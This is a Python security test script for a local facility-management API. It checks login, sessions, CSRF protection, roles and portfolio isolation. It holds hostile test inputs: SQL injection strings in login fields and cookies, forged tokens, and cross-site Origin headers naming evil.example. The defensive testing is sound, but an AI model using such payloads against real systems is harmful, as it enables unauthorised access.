# v0.4.4.3 - API security: authentication, sessions, CSRF, roles, isolation between portfolios, hostile requests.
# Rule under test: every user reaches only the operations and the data they are authorised for.
# Usage (Linux/macOS, needs a pty and a built Release API; no internet, no GeoPackage):
#   python3 tools/test_api_security_v0443.py <repo root> <empty work folder>
# The server must not already be running on port 8765. Exit code 1 if any check fails.
# v0.4.43.2 (phase G): the port the program is expected on is configurable with the environment variable SWISSFM_PORTA_GEO (default 8765, unchanged; Geo itself always listens on 8765:
# the variable exists for a build that listens elsewhere, and so that every assertion that names the port follows it). With the argument «--rete-privata» the script runs ITSELF in a private
# network namespace (`unshare -n`, root, Linux; loopback brought up) so that the 8765 of the computer is never opened: nothing else changes, no assertion is weakened.
import sys as _sys_h7; _sys_h7.dont_write_bytecode = True   # v0.4.43.2 correction cycle 2 (H-7): no bytecode, set BEFORE any sibling module is imported (a suite run without -B leaves no __pycache__ under tools/)
import pty,os,sys,time,subprocess,json,urllib.request,urllib.error,http.cookiejar,shutil,sqlite3,re,hashlib,base64,datetime,http.client
if "--rete-privata" in sys.argv and "--dentro" not in sys.argv:
    if os.geteuid()!=0 or not os.path.exists("/usr/bin/unshare"):
        print("NOT_RUN: serve root e `unshare` per la rete privata.",flush=True);sys.exit(2)
    print("(isolamento: la prova gira in uno spazio di rete privato; la porta del computer non viene toccata)",flush=True)
    sys.exit(subprocess.call(["unshare","-n","--kill-child",sys.executable,os.path.abspath(__file__)]+sys.argv[1:]+["--dentro"]))
if "--dentro" in sys.argv:
    import fcntl,socket,struct
    _s=socket.socket(socket.AF_INET,socket.SOCK_DGRAM);_f=struct.unpack("16sH14x",fcntl.ioctl(_s.fileno(),0x8913,struct.pack("16sH14x",b"lo",0)))[1]
    fcntl.ioctl(_s.fileno(),0x8914,struct.pack("16sH14x",b"lo",_f|1));_s.close()
sys.argv=[a for a in sys.argv if a not in ("--rete-privata","--dentro")]
PORTA=int(os.environ.get("SWISSFM_PORTA_GEO","8765"))
ROOT=os.path.abspath(sys.argv[1]);WORK=os.path.abspath(sys.argv[2]);DB=WORK+"/swissfm.sqlite";DLL=ROOT+"/src/SwissFm.Api/bin/Release/net10.0/SwissFm.Api.dll"
shutil.rmtree(WORK,ignore_errors=True);os.makedirs(WORK)
env=dict(os.environ,SWISSFM_GPKG=WORK+"/nessun.gpkg",SWISSFM_DB=DB,NO_PROXY="localhost,127.0.0.1",HTTPS_PROXY="http://127.0.0.1:9",https_proxy="http://127.0.0.1:9")
B="http://localhost:%d"%PORTA;ok=fail=0;section=""
def sec(t):
    global section;section=t;print("\n== "+t)
def check(name,cond,detail=""):
    global ok,fail
    if cond: ok+=1
    else: fail+=1
    print(("  PASS " if cond else "  FAIL ")+name+(" | "+str(detail)[:600] if (detail!="" and not cond) else ""))
def cli(args,secrets=()):
    m,s=pty.openpty();p=subprocess.Popen(["dotnet",DLL]+args,stdin=s,stdout=s,stderr=s,env=env,cwd=ROOT);os.close(s)
    for x in secrets: time.sleep(2.5);os.write(m,(x+"\r").encode())
    out=b""
    try:
        while True:
            d=os.read(m,4096)
            if not d:break
            out+=d
    except OSError:pass
    return p.wait(),out.decode(errors="replace").replace("\r","")
def sql(q,a=()):
    c=sqlite3.connect(DB,timeout=20)
    try:
        r=c.execute(q,a).fetchall();c.commit();return r
    finally:c.close()
seq=[0]
def idem():
    seq[0]+=1;return "sec-test-key-%012d"%seq[0]
def raw(method,path,headers=None,data=None,opener=None,host=None):
    """One request with full control of the headers. Returns (status, headers, body bytes)."""
    if host is not None or opener is None and method not in("GET","POST"):
        c=http.client.HTTPConnection("127.0.0.1",PORTA,timeout=30);h=dict(headers or {})
        if host is not None:h["Host"]=host
        try:
            c.request(method,path,body=data,headers=h);r=c.getresponse();return r.status,dict(r.getheaders()),r.read()
        except Exception as e:return 0,{},repr(e).encode()
        finally:c.close()
    o=opener or urllib.request.build_opener(urllib.request.ProxyHandler({}))
    r=urllib.request.Request(B+path,method=method,data=data,headers=headers or {})
    try:
        with o.open(r,timeout=60) as x:return x.status,dict(x.headers),x.read()
    except urllib.error.HTTPError as e:return e.code,dict(e.headers),e.read()
    except Exception as e:return 0,{},repr(e).encode()
class S:
    """A browser session: cookie jar plus CSRF token."""
    def __init__(s,user=None,pw=None):
        s.jar=http.cookiejar.CookieJar();s.o=urllib.request.build_opener(urllib.request.ProxyHandler({}),urllib.request.HTTPCookieProcessor(s.jar));s.csrf=None;s.user=user;s.status=None;s.me=None
        if user:s.status=s.login(user,pw)
    def login(s,u,p):
        c,h,b=raw("POST","/api/auth/login",{"Content-Type":"application/json"},json.dumps({"username":u,"password":p}).encode(),s.o);s.login_headers=h
        try:j=json.loads(b)
        except Exception:j=None
        if c==200:s.csrf=j["csrf"];s.me=j
        return c
    def cookie(s):
        return next((k.value for k in s.jar if k.name=="swissfm_net_sid"),None)
    def get(s,path):
        c,h,b=raw("GET",path,{},None,s.o)
        try:return c,json.loads(b or b"null"),b
        except Exception:return c,None,b
    def post(s,path,body,csrf=True,headers=None):
        h={"Content-Type":"application/json","Idempotency-Key":idem()}
        if csrf and s.csrf:h["X-CSRF-Token"]=s.csrf
        h.update(headers or {})
        c,hh,b=raw("POST",path,h,body if isinstance(body,bytes) else json.dumps(body).encode(),s.o)
        try:return c,json.loads(b or b"null")
        except Exception:return c,b.decode(errors="replace")
PW={"capo":"Passw0rd-lunga-capo!","anna":"Passw0rd-lunga-anna!","bruno":"Passw0rd-lunga-bruno","lea":"Passw0rd-lunga-lea!!","zeno":"Passw0rd-lunga-zeno!","dino":"Passw0rd-lunga-dino!","ugo":"Passw0rd-lunga-ugo!!","eva":"Passw0rd-lunga-eva!!"}

# ---------------------------------------------------------------- installation: two portfolios, six people
sec("Preparazione")
c,o=cli(["--prepare"]);check("banca dati nuova",c==0,o)
c,o=cli(["--bootstrap-admin","capo"],[PW["capo"],PW["capo"]]);check("amministratore creato",c==0,o)
for u,role in(("anna","MANAGER"),("bruno","MANAGER"),("lea","ANALYST"),("zeno","MANAGER"),("dino","MANAGER"),("ugo","MANAGER"),("eva","MANAGER")):
    c,o=cli(["--add-user",u,role],[PW[u],PW[u]]);check(f"utente {u} ({role})",c==0,o)
log=open(WORK+"/api.log","wb");server=subprocess.Popen(["dotnet",DLL],env=env,cwd=ROOT,stdout=log,stderr=log,stdin=subprocess.DEVNULL)
def stop():
    server.terminate()
    try:server.wait(10)
    except Exception:server.kill()
import atexit;atexit.register(stop)
for _ in range(60):
    time.sleep(0.5)
    if raw("GET","/api/health")[0]==200:break
check("programma avviato",raw("GET","/api/health")[0]==200)
capo=S("capo",PW["capo"]);check("accesso amministratore",capo.status==200)
c,j=capo.post("/api/portfolios",{"name":"Portafoglio A"});PA=j.get("id") if isinstance(j,dict) else None
c,j=capo.post("/api/portfolios",{"name":"Portafoglio B"});PB=j.get("id") if isinstance(j,dict) else None
check("due portafogli",PA==1 and PB==2,(PA,PB))
for egid,name in((900000001,"Edificio A Via Segreta 1"),(900000002,"Edificio B Via Altrui 2")):
    sql("INSERT INTO buildings(egid,name,municipality,canton,source) VALUES(?,?,'Mendrisio','TI','manual')",(egid,name))
Y=datetime.date.today().year
T=datetime.date.today();D=lambda n:(T+datetime.timedelta(days=n)).isoformat()
# v0.4.14: the window is written in UTC, so it is taken from the UTC day (with the local day the test failed in the first hour after midnight)
U=datetime.datetime.now(datetime.timezone.utc).date();DU=lambda n:(U+datetime.timedelta(days=n)).isoformat()
WIN=f"&from={DU(-3)}T00:00:00Z&to={DU(0)}T00:00:00Z"
for pid,bid in((1,1),(2,2)):
    c,j=capo.post("/api/membership",{"portfolio_id":pid,"building_id":bid,"valid_from":f"{Y-1}-01-01","valid_to":None,"evidence_ref":"Prova di sicurezza"});check(f"edificio {bid} nel portafoglio {pid}",c==200,(c,j))
for u,p in(("anna","1"),("lea","1"),("dino","1"),("ugo","1"),("bruno","2")):
    c,o=cli(["--grant-portfolio",u,p]);check(f"{u} autorizzato sul portafoglio {p}",c==0,o)
anna=S("anna",PW["anna"]);bruno=S("bruno",PW["bruno"]);lea=S("lea",PW["lea"]);zeno=S("zeno",PW["zeno"])
check("accesso di anna, bruno, lea, zeno",[anna.status,bruno.status,lea.status,zeno.status]==[200]*4,[anna.status,bruno.status,lea.status,zeno.status])

# Portfolio A is filled with one of everything, by anna (writer) and capo (second person).
# Dates in the recorded sequence are moved to today; the telemetry samples are moved so that the last one is half an hour old,
# whatever the time of day (the alarm rule looks at recent samples only).
delta=(datetime.date.today()-datetime.date(2026,11,21)).days
now=datetime.datetime.now(datetime.timezone.utc).replace(second=0,microsecond=0,tzinfo=None);now-=datetime.timedelta(minutes=now.minute%15+30)
dsec=now-datetime.datetime(2026,11,21,20,30)
def shift(text):
    def stamp(m):return (datetime.datetime.strptime(m.group(0),"%Y-%m-%dT%H:%M:%SZ")+dsec).strftime("%Y-%m-%dT%H:%M:%SZ")
    def one(m):
        d=datetime.date.fromisoformat(m.group(0))
        return (d+datetime.timedelta(days=delta)).isoformat() if d>=datetime.date(2026,11,1) else m.group(0)
    return re.sub(r"\d{4}-\d{2}-\d{2}(?!T)",one,re.sub(r"\d{4}-\d{2}-\d{2}T\d{2}:\d{2}:\d{2}Z",stamp,text))
VAL=json.loads(shift(open(os.path.join(ROOT,"tools","security_payloads_v0443.json"),encoding="utf-8").read()))
who={"writer":anna,"reviewer":capo};setup_bad=[];last_doc=None
for v in VAL:
    if "/documents/" in v["path"] and last_doc:v["path"]=f"/api/documents/{last_doc}/verify"
    c,j=who[v["user"]].post(v["path"],v["body"])
    if v["path"]=="/api/documents" and c==200 and isinstance(j,dict):last_doc=j.get("id") or j.get("document_id")
    if c!=200:setup_bad.append((v["path"],c,j))
check(f"portafoglio A popolato: {len(VAL)} operazioni legittime accettate",not setup_bad,setup_bad)
c,j=anna.post("/api/areas",{"portfolio_id":1,"building_id":1,"area_code":"SIA416_GF","area_m2":812.5,"valid_from":f"{Y-1}-01-01","verification_status":"PENDING","source_document":"Piano Via Segreta"});check("superficie registrata in A",c==200,(c,j))
MARK=["Via Segreta","Caldaia a gas CT-01","Perdita valvola","Termoservizi","F-2026-0412","C-2026-01","GAS-01","GW-01","PICCO-POTENZA","Sostituzione caldaia","Controllo bruciatore","HV-1","Portafoglio A"]
QUIET={"fm_security_events","fm_net_sessions","sqlite_sequence"}
def fingerprint():
    """Hash of every row of every table that holds business data, plus the row count."""
    c=sqlite3.connect("file:"+DB+"?mode=ro",uri=True,timeout=20);h=hashlib.sha256();n=0
    try:
        for (t,) in c.execute("SELECT name FROM sqlite_master WHERE type='table' AND name NOT LIKE 'sqlite_%' ORDER BY name").fetchall():
            if t in QUIET or "idempot" in t.lower():continue
            rows=c.execute(f'SELECT * FROM "{t}"').fetchall();n+=len(rows)
            for r in sorted(map(repr,rows)):h.update(t.encode()+r.encode())
    finally:c.close()
    return h.hexdigest(),n
BASE=fingerprint();print(f"     righe di dati nella banca dati: {BASE[1]}")

# ---------------------------------------------------------------- every route is known to this test
sec("Inventario delle rotte")
src=open(os.path.join(ROOT,"src","SwissFm.Api","Program.cs"),encoding="utf-8").read()
ROUTES=sorted(set((m.group(1).upper(),m.group(2)) for m in re.finditer(r'app\.Map(Get|Post|Put|Delete|Patch)\(\s*"([^"]+)"',src))|
              set((x,m.group(1)) for m in re.finditer(r'app\.MapMethods\("([^"]+)",new\[\]\{([^}]*)\}',src) for x in re.findall(r'"(\w+)"',m.group(2))))
PUBLIC_GET={"/","/api/health","/api/registry/mode","/api/geo/status","/api/geo/municipalities","/api/geo/layers","/api/geo/search-filters","/api/geo/viewport","/api/geo/coordinates","/api/geo/area-summary"}
GONE={"/api/expenses","/api/summary"}
Q={ # query string for each private GET route, pointing at portfolio A's own things
 "/api/fm/{pid:long}/telemetry/live/building/{bid:long}":"","/api/fm/{pid:long}/telemetry/occupancy/building/{bid:long}":"",   # v0.4.30
 "/api/auth/me":"","/api/portfolios":"","/api/fm/service-codes":"","/api/fm/telemetry/catalog":"",
 "/api/geo/search":"?q=Via%20Municipio","/api/geo/search-v2":"?q=Via%20Municipio","/api/geo/building":"?egid=11158706","/api/geo/building-dossier":"?egid=11158706","/api/geo/federal-rea":"?egid=11158706",
 "/api/portfolio/{pid:long}/overview":f"?year={Y}","/api/portfolio/{pid:long}/building/{bid:long}/management":f"?year={Y}","/api/portfolio/{pid:long}/building/{bid:long}/membership":"",
 "/api/portfolio/{pid:long}/egid-status":"?egids=900000001,900000002","/api/portfolio/{pid:long}/registry-check":"","/api/portfolio/{pid:long}/building/{bid:long}/registry-history":"","/api/fm/{pid:long}/diagnostics":"",
 "/api/fm/{pid:long}/contracts":"?building=1","/api/fm/{pid:long}/meter-readings":"?building=1","/api/fm/{pid:long}/invoice-context":"?building=1","/api/fm/{pid:long}/invoice-duplicates":"?supplier=Termoservizi&ref=F-2026-0412&amount=100.00&date=2026-11-01",
 "/api/fm/{pid:long}/queue":"","/api/fm/{pid:long}/building/{bid:long}":f"?year={Y}","/api/fm/{pid:long}/orders":"","/api/fm/{pid:long}/orders/counts":"","/api/fm/{pid:long}/assignees":"",
 "/api/fm/{pid:long}/condition/board":"","/api/fm/{pid:long}/costs/board":f"?year={Y}","/api/fm/{pid:long}/buildings/status":"","/api/fm/{pid:long}/map":f"?year={Y}","/api/fm/{pid:long}/map.geojson":f"?year={Y}","/api/fm/{pid:long}/buildings/{bid:long}/positions":"","/api/fm/{pid:long}/inbox":"","/api/fm/{pid:long}/approvals":"?kind=invoices","/api/fm/{pid:long}/choices":"?building=1",
 "/api/fm/{pid:long}/orders/{oid:long}":"","/api/fm/{pid:long}/orders/{oid:long}/events":"","/api/fm/{pid:long}/plans":"","/api/fm/{pid:long}/controls":"",
 "/api/fm/{pid:long}/evidence/{eid:long}":"","/api/fm/{pid:long}/telemetry/building/{bid:long}":"","/api/fm/{pid:long}/telemetry/series":"?point_id=1"+WIN,"/api/fm/{pid:long}/telemetry/consumption":"?point_id=1"+WIN,
 "/api/fm/{pid:long}/alarms/building/{bid:long}":"","/api/fm/{pid:long}/alarms":"","/api/fm/{pid:long}/energy/board":"?building=1","/api/fm/{pid:long}/energy/overview":f"?year={Y}",
 "/api/fm/{pid:long}/energy/profile":"?point_id=1"+WIN,"/api/fm/{pid:long}/energy/compare":"?point_id=1"+WIN+f"&compare_from={DU(-6)}T00:00:00Z&compare_to={DU(-3)}T00:00:00Z",
 "/api/fm/{pid:long}/energy/hdd-summary":f"?building_id=1&from={D(-3)}&to={D(0)}&station=LUG&method=HDD20"}
ADMIN_GET={"/api/portfolio/{pid:long}/egid-status"}      # v0.4.26 administrator only; v0.4.29: also the manager of that portfolio (analyst and other portfolios: 403)
DOMAIN_400={"/api/fm/{pid:long}/telemetry/consumption"}   # authorised, but the recorded point is not a cumulative index: 400 with that reason
DISABLED={"/api/ledger/reconcile"}                         # switched off in this version: 503 for every signed-in user, nothing is written
EXTRA_POST={ # POST routes not in the recorded sequence: a body that is valid for portfolio A
 "/api/fm/telemetry/live/bindings":{"portfolio_id":1,"point_id":1,"topic":"edificio/sala/co2","value_key":"","min_interval_seconds":None,"evidence_ref":"x"},   # v0.4.30
 "/api/fm/telemetry/live/bindings/{id:long}/retire":{"portfolio_id":1,"evidence_ref":"x"},"/api/fm/telemetry/occupancy-models":{"portfolio_id":1,"co2_point_id":1,"volume_m3":"120","air_changes_per_hour":"1.5","evidence_ref":"x"},
 "/api/fm/telemetry/occupancy-models/{id:long}/retire":{"portfolio_id":1,"evidence_ref":"x"},
 "/api/auth/login":None,"/api/auth/logout":None,"/api/auth/me/display-name":None,"/api/users/{uid:long}/display-name":None,"/api/portfolios":{"name":"Portafoglio di un altro"},
 "/api/buildings/add":{"portfolio_id":1,"egid":11158706},"/api/buildings/remove":{"portfolio_id":1,"building_id":1},"/api/buildings/membership-start":{"portfolio_id":1,"building_id":1,"valid_from":f"{Y-2}-01-01","evidence_ref":"x"},
 "/api/membership":{"portfolio_id":1,"building_id":2,"valid_from":f"{Y}-01-01","valid_to":None,"evidence_ref":"x"},"/api/membership/close":{"portfolio_id":1,"membership_id":1,"valid_to":f"{Y}-12-31","evidence_ref":"x"},
 "/api/areas":{"portfolio_id":1,"building_id":1,"area_code":"SIA416_GF","area_m2":100.0,"valid_from":f"{Y}-01-01","verification_status":"PENDING","source_document":"Piano"},"/api/areas/close":{"portfolio_id":1,"area_id":1,"valid_to":f"{Y}-12-31","evidence_ref":"x"},
 "/api/ledger/reconcile":{"portfolio_id":1,"building_id":1,"year":Y-1,"gl_opex_total_chf":"0.00","reconciliation_document":"x"},
 "/api/documents/{id:long}/reject":{"portfolio_id":1,"reason":"Prova di sicurezza"},
 "/api/fm/meter-indexes/annul":{"portfolio_id":1,"index_id":1,"reason":"Prova di sicurezza"},
 "/api/fm/contract-decision":{"portfolio_id":1,"contract_id":1,"term_end":"2026-12-31","decision":"RENEGOTIATE","sent_on":None,"note":"x"},
 "/api/fm/contract-late":{"portfolio_id":1,"contract_id":1,"request_id":1,"action":"REJECT","note":"Prova di sicurezza"},
 "/api/fm/contract-notice":{"portfolio_id":1,"contract_id":1,"contract_type":"SERVICE","notice_months":3,"renewal_months":12,"termination_rule":"TERM_END","evidence_ref":"x"},
 "/api/buildings/registry-check":{"portfolio_id":1,"building_id":1},
 "/api/buildings/registry-apply":{"portfolio_id":1,"building_id":1,"fields":["municipality"],"keep":[],"checked_at_utc":"2026-01-01T00:00:00Z"},
 "/api/fm/buildings/position":{"portfolio_id":1,"building_id":1,"e":2720183.18,"n":1081187.06,"note":"Prova di sicurezza"},
 "/api/fm/renewal-fund/withdraw":{"portfolio_id":1,"balance_id":1,"reason":"x","evidence_ref":"x"},"/api/documents/{id:long}/verify":None,"/api/expenses":None}
recorded=set(re.sub(r"/api/documents/\d+/verify","/api/documents/{id:long}/verify",v["path"]) for v in VAL)
unknown=[r for r in ROUTES if not(r[0]=="GET" and (r[1] in PUBLIC_GET or r[1] in GONE or r[1] in Q) or r[0]=="POST" and (r[1] in recorded or r[1] in EXTRA_POST) or r[0]=="HEAD")]
check(f"tutte le {len(ROUTES)} rotte del programma sono coperte da questa prova",not unknown,unknown)
check("nessuna rotta di scrittura diversa da POST",not[r for r in ROUTES if r[0] in("PUT","DELETE","PATCH")])
def url(t,pid=1,bid=1,oid=1,eid=1):return re.sub(r"\{pid:long\}",str(pid),re.sub(r"\{bid:long\}",str(bid),re.sub(r"\{oid:long\}",str(oid),re.sub(r"\{eid:long\}",str(eid),t))))+Q[t]
PRIV=[t for m,t in ROUTES if m=="GET" and t in Q];SCOPED=[t for t in PRIV if "{pid" in t]
WRITES=[dict(v) for v in VAL]+[{"user":"writer","path":p.replace("{id:long}",str(last_doc or 1)),"body":b} for p,b in EXTRA_POST.items() if b is not None]

def refused(path,code):return code==(503 if path in DISABLED else 403)
# ---------------------------------------------------------------- authentication
sec("Autenticazione")
bad=[(t,raw("GET",url(t))[0]) for t in PRIV];bad=[x for x in bad if x[1]!=401];check(f"senza accesso: le {len(PRIV)} letture private rispondono 401",not bad,bad)
leak=[]
for t in PRIV+sorted(PUBLIC_GET):
    c,h,b=raw("GET",url(t) if t in Q else t+("?q=2720113%201081027" if t.endswith("coordinates") else ""));text=b.decode(errors="replace")
    if any(m in text for m in MARK):leak.append(t)
check("senza accesso: nessun dato dei portafogli in alcuna risposta, rotte pubbliche comprese",not leak,leak)
bad=[]
for v in WRITES:
    c,h,b=raw("POST",v["path"],{"Content-Type":"application/json","Idempotency-Key":idem()},json.dumps(v["body"]).encode())
    if c!=401:bad.append((v["path"],c))
check(f"senza accesso: le {len(WRITES)} scritture rispondono 401",not bad,bad)
a=S();c1,_,b1=raw("POST","/api/auth/login",{"Content-Type":"application/json"},json.dumps({"username":"eva","password":"sbagliata-sbagliata"}).encode())
c2,_,b2=raw("POST","/api/auth/login",{"Content-Type":"application/json"},json.dumps({"username":"nessuno","password":"sbagliata-sbagliata"}).encode())
check("password sbagliata e utente inesistente: stessa risposta (nessun elenco di utenti)",c1==c2==401 and b1==b2,(c1,b1,c2,b2))
for name,u,p in(("password vuota","eva",""),("password di 5000 caratteri","eva","x"*5000),("iniezione SQL nel nome","eva' OR '1'='1","x"*12),("iniezione SQL nella password","eva","' OR '1'='1' --"),("nome con spazi e maiuscole errato","EVA ","sbagliata-sbagliata"),("nome di 300 caratteri","a"*300,"x"*12),("password nulla","eva",None),("nome numerico",12345,"x"*12)):
    c,h,b=raw("POST","/api/auth/login",{"Content-Type":"application/json"},json.dumps({"username":u,"password":p}).encode());check(f"accesso rifiutato: {name} → {c}",c in(400,401,429) and b"csrf" not in b,(c,b[:120]))
check("il nome utente non distingue maiuscole (accesso valido con «Zeno»)",S("Zeno",PW["zeno"]).status==200)
codes=[S().login("ugo","sbagliata-%d-sbagliata"%i) for i in range(7)];check("dopo 5 password sbagliate l'utente è messo in pausa (429)",codes[:5]==[401]*5 and codes[5:]==[429,429],codes)
check("in pausa anche con la password giusta",S().login("ugo",PW["ugo"])==429)
check("la pausa riguarda solo quell'utente",S("zeno",PW["zeno"]).status==200)
c,h,b=raw("POST","/api/auth/login",{"Content-Type":"text/plain"},json.dumps({"username":"zeno","password":PW["zeno"]}).encode());check(f"accesso con Content-Type text/plain (modulo di un altro sito) rifiutato → {c}",c in(400,415) and "Set-Cookie" not in h,(c,h))
c,h,b=raw("POST","/api/auth/login",{"Content-Type":"application/json","Origin":"https://evil.example"},json.dumps({"username":"zeno","password":PW["zeno"]}).encode());check("accesso avviato da un altro sito rifiutato (403), nessun cookie",c==403 and "Set-Cookie" not in h,(c,h))
c,h,b=raw("GET","/api/auth/login");check(f"le credenziali non si passano per indirizzo (GET → {c})",c in(404,405))
stored=sql("SELECT u.username,length(n.password_hash),n.iterations,n.algorithm,length(n.salt) FROM fm_net_passwords n JOIN fm_users u ON u.id=n.user_id")
check("password salvate solo come PBKDF2-SHA256, almeno 600 000 iterazioni, sale di 32 byte",all(r[1]==32 and r[2]>=600000 and r[3]=="PBKDF2-SHA256" and r[4]==32 for r in stored) and len(stored)==8,stored)
dump=open(DB,"rb").read()+(open(DB+"-wal","rb").read() if os.path.exists(DB+"-wal") else b"")
check("nessuna password in chiaro nel file della banca dati",not any(p.encode() in dump for p in PW.values()))

# ---------------------------------------------------------------- sessions
sec("Sessioni")
z=S("zeno",PW["zeno"]);ck=z.login_headers.get("Set-Cookie","")
check("cookie di sessione: HttpOnly, SameSite=Strict, Path=/, durata 8 ore",all(x in ck.lower() for x in("httponly","samesite=strict","path=/","max-age=28800")),ck)
tok=z.cookie();check("identificativo di sessione di almeno 256 bit, casuale",tok and len(tok)>=43 and tok!=S("zeno",PW["zeno"]).cookie())
check("nella banca dati c'è solo l'impronta dell'identificativo, non l'identificativo",tok.encode() not in open(DB,"rb").read()+(open(DB+"-wal","rb").read() if os.path.exists(DB+"-wal") else b""))
def with_cookie(value,path="/api/auth/me"):return raw("GET",path,{"Cookie":"swissfm_net_sid="+value})[0]
check("cookie valido accettato",with_cookie(tok)==200)
for name,v in(("modificato di un carattere",tok[:-1]+("A" if tok[-1]!="A" else "B")),("vuoto",""),("di 5000 caratteri","a"*5000),("con iniezione SQL","' OR 1=1 --"),("impronta SHA-256 al posto dell'identificativo",hashlib.sha256(tok.encode()).hexdigest()),("identificativo utente «1»","1"),("nome utente","capo")):
    check(f"cookie {name}: rifiutato",with_cookie(v)==401)
z2=S("zeno",PW["zeno"]);c,j=z.post("/api/auth/logout",{});check("uscita",c==200,(c,j))
check("dopo l'uscita il vecchio cookie non vale più",with_cookie(tok)==401)
check("l'altra sessione dello stesso utente resta valida",z2.get("/api/auth/me")[0]==200)
c,j=z2.post("/api/auth/logout",{},csrf=False);check("non si può far uscire qualcuno senza il suo token (CSRF sull'uscita)",c==403 and z2.get("/api/auth/me")[0]==200,(c,j))
z3=S("zeno",PW["zeno"]);t3=z3.cookie();sql("UPDATE fm_net_sessions SET expires_unix=? WHERE token_hash=?",(int(time.time())-1,hashlib.sha256(t3.encode()).hexdigest()))
check("sessione scaduta: rifiutata in lettura",z3.get("/api/auth/me")[0]==401)
check("sessione scaduta: rifiutata in scrittura",z3.post("/api/portfolios",{"name":"x"})[0]==401)
d=S("dino",PW["dino"]);check("dino lavora sul portafoglio A",d.get("/api/portfolio/1/overview")[0]==200)
sql("DELETE FROM fm_user_portfolios WHERE user_id=(SELECT id FROM fm_users WHERE username='dino')")
check("permesso tolto: la sessione già aperta perde subito l'accesso (lettura)",d.get("/api/portfolio/1/overview")[0]==403)
check("permesso tolto: la sessione già aperta perde subito l'accesso (scrittura)",d.post("/api/assets",VAL[0]["body"])[0]==403)
sql("INSERT INTO fm_user_portfolios(user_id,portfolio_id) SELECT id,1 FROM fm_users WHERE username='dino'");sql("UPDATE fm_users SET role='ANALYST' WHERE username='dino'")
check("ruolo abbassato a sola lettura: la sessione già aperta non scrive più",d.post("/api/assets",VAL[0]["body"])[0]==403 and d.get("/api/portfolio/1/overview")[0]==200)
sql("UPDATE fm_users SET disabled=1 WHERE username='dino'")
check("utente disattivato: la sessione già aperta è rifiutata",d.get("/api/auth/me")[0]==401 and d.get("/api/portfolio/1/overview")[0]==401)
check("utente disattivato: non può più accedere",S().login("dino",PW["dino"])==401)
z4=S("zeno",PW["zeno"]);zid=str(z4.me["id"]);c,o=cli(["--reset-user",zid],["Passw0rd-nuova-zeno!","Passw0rd-nuova-zeno!"])
check("cambio password: tutte le sessioni dell'utente sono chiuse",c==0 and z4.get("/api/auth/me")[0]==401 and z2.get("/api/auth/me")[0]==401,(c,o))
check("cambio password: la vecchia non vale più, la nuova sì",S().login("zeno",PW["zeno"])==401 and S().login("zeno","Passw0rd-nuova-zeno!")==200)
PW["zeno"]="Passw0rd-nuova-zeno!";zeno=S("zeno",PW["zeno"])
c,j,_=anna.get("/api/auth/me");check("la sessione descrive solo sé stessa (nessuna impronta di password, nessun altro utente)",c==200 and set(j)=={"id","username","role","display_name","csrf"} and j["username"]=="anna",j)

# ---------------------------------------------------------------- CSRF
sec("CSRF e richieste da altri siti")
bad=[]
for v in WRITES:
    c,j=anna.post(v["path"],v["body"],csrf=False)
    if c!=403:bad.append((v["path"],c))
check(f"senza token: le {len(WRITES)} scritture rispondono 403",not bad,bad)
OTHER=S("anna",PW["anna"]);check("seconda sessione di anna",OTHER.status==200,OTHER.status)
for name,h in(("token di un altro utente",{"X-CSRF-Token":bruno.csrf}),("token dell'amministratore",{"X-CSRF-Token":capo.csrf}),("token vuoto",{"X-CSRF-Token":""}),("token di zeri",{"X-CSRF-Token":"0"*43}),("token di 5000 caratteri",{"X-CSRF-Token":"a"*5000}),
              ("token di un'altra sessione dello stesso utente",{"X-CSRF-Token":OTHER.csrf}),("token giusto ma Origin di un altro sito",{"Origin":"https://evil.example"}),("Origin «null» (pagina isolata)",{"Origin":"null"}),
              ("Origin con la porta sbagliata",{"Origin":"http://localhost:9999"}),("Origin che contiene localhost",{"Origin":"http://localhost:%d.evil.example"%PORTA})):
    c,j=anna.post("/api/assets",dict(VAL[0]["body"],name="CSRF "+name),headers=h);check(f"{name}: rifiutato",c==403,(c,j))
URLTOK=S("anna",PW["anna"])   # its token ends up in the request line on purpose, so this session is left out of the log check below
c,h,b=raw("POST","/api/assets?csrf="+URLTOK.csrf+"&X-CSRF-Token="+URLTOK.csrf,{"Content-Type":"application/json","Idempotency-Key":idem()},json.dumps(VAL[0]["body"]).encode(),URLTOK.o);check("token nell'indirizzo invece che nell'intestazione: rifiutato",c==403,c)
c,h,b=raw("POST","/api/assets",{"Content-Type":"application/json","Idempotency-Key":idem(),"X-CSRF-Token":anna.csrf,"Origin":"http://localhost:%d"%PORTA},json.dumps(dict(VAL[0]["body"],name="Dalla pagina del programma")).encode(),anna.o);check("la pagina del programma stesso continua a funzionare",c==200,(c,b[:200]))
BASE=fingerprint()
c,h,b=raw("GET","/api/portfolios",{"Origin":"https://evil.example"},None,anna.o);check("nessuna apertura ad altri siti (nessuna intestazione CORS)",not any(k.lower().startswith("access-control") for k in h),h)
c,h,b=raw("OPTIONS","/api/assets",{"Origin":"https://evil.example","Access-Control-Request-Method":"POST","Access-Control-Request-Headers":"x-csrf-token,content-type"});check(f"richiesta preliminare di un altro sito non autorizzata (OPTIONS → {c})",not any(k.lower().startswith("access-control") for k in h),h)
changed=[]
for t in PRIV:
    before=fingerprint();anna.get(url(t))
    if fingerprint()!=before:changed.append(t)
check("nessuna lettura (GET) modifica dati: un collegamento da un altro sito non può agire",not changed,changed)

# ---------------------------------------------------------------- roles
sec("Ruoli")
rd=[(t,lea.get(url(t))[0]) for t in SCOPED if t not in ADMIN_GET];nb=[x for x in rd if x[1]!=(400 if x[0] in DOMAIN_400 else 200)];check(f"sola lettura (ANALYST): legge le {len(rd)} viste del proprio portafoglio",not nb,nb)
nb=[(t,lea.get(url(t))[0]) for t in ADMIN_GET];nb=[x for x in nb if x[1]!=403];check("ANALYST: lo stato degli EGID → 403, anche sul proprio portafoglio",not nb,nb)
nb=[(t,anna.get(url(t))[0]) for t in ADMIN_GET];nb=[x for x in nb if x[1]!=200];check("MANAGER (v0.4.29): lo stato degli EGID sul proprio portafoglio → 200",not nb,nb)
bad=[]
for v in WRITES:
    c,j=lea.post(v["path"],v["body"])
    if not refused(v["path"],c):bad.append((v["path"],c,j))
check(f"sola lettura (ANALYST): le {len(WRITES)} scritture rispondono 403",not bad,bad)
ADMIN_ONLY=["/api/portfolios","/api/buildings/membership-start","/api/membership","/api/membership/close","/api/buildings/registry-apply"]
MANAGER_OWN=["/api/buildings/add","/api/buildings/remove"]   # v0.4.29: the manager on his own portfolio (rules in the building routes); these two are not probed as «admin only»
PROBE_SKIP=ADMIN_ONLY+MANAGER_OWN
